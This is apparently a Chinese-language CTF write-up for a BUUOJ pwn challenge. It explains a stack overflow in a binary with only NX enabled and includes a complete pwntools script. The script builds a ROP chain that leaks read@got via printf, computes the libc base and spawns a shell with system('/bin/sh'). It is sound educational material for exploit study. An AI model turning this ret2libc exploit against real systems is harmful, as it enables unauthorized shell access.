


- [[#老样子，先看IDA|老样子，先看IDA]]
- [[#遇到阻碍：|遇到阻碍：]]
- [[#如何找format_str|如何找format_str]]
- [[#猜测|猜测]]
- [[#exp：|exp：]]





# 老样子，先看IDA

![Pasted image 20260421190731.png](<../pictures/Pasted image 20260421190731.png>)

很明显的一个栈溢出漏洞利用。

checksec，也是只开了NX

但是是动态调用，并且没有system，考虑二次调用

---





# 遇到阻碍：

构造第一个payload时，我们一开始使用的是

`rdi_ret + printf_got + printf_plt`

发现本地能打通，但是远程就不行了，完全不知道怎么回事，后来上网搜，换成：

`rdi_ret + format_str + rsi_r15_ret + read_got + 0 + printf`

就可以了



# 如何找format_str

在IDA中发现

![Pasted image 20260421191333.png](<../pictures/Pasted image 20260421191333.png>)

- 有格式化字符串，查看地址，是

![Pasted image 20260421191359.png](<../pictures/Pasted image 20260421191359.png>)

去gdb，

![Pasted image 20260421191429.png](<../pictures/Pasted image 20260421191429.png>)

可以慢慢一步步把格式化字符串的地址给逼出来

---



# 猜测

got 还没加载出来




# exp：

```python
from pwn import *
context(arch='amd64', os='linux', log_level='debug')
p = process('./a')
p = remote('node5.buuoj.cn', 28106)
elf = ELF('./a')
libc=ELF('./libc.so.6')
# libc=ELF('/lib/x86_64-linux-gnu/libc.so.6')

printf = elf.plt['printf']
read_got = elf.got['read']
rdi_ret = 0x0000000000400733
rsi_r15_ret = 0x0000000000400731
format_str =0x400790
main_addr = 0x400636

payload = b'a' *0x28 + p64(rdi_ret) + p64(format_str)
payload += p64(rsi_r15_ret) + p64(read_got) + p64(0) + p64(printf) + p64(main_addr)
p.recvuntil(b"What's your name? ")
p.send(payload)
print(p.recvuntil(b'\n'))

leak = u64(p.recv(6).ljust(8, b'\x00'))
base = leak-libc.sym['read']
print(hex(base))
libc.address=base
system=libc.sym['system']
binsh = next(libc.search(b'/bin/sh'))

payload = b'a' *0x28 + p64(rdi_ret) + p64(binsh) + p64(system)
p.send(payload)
p.interactive()
```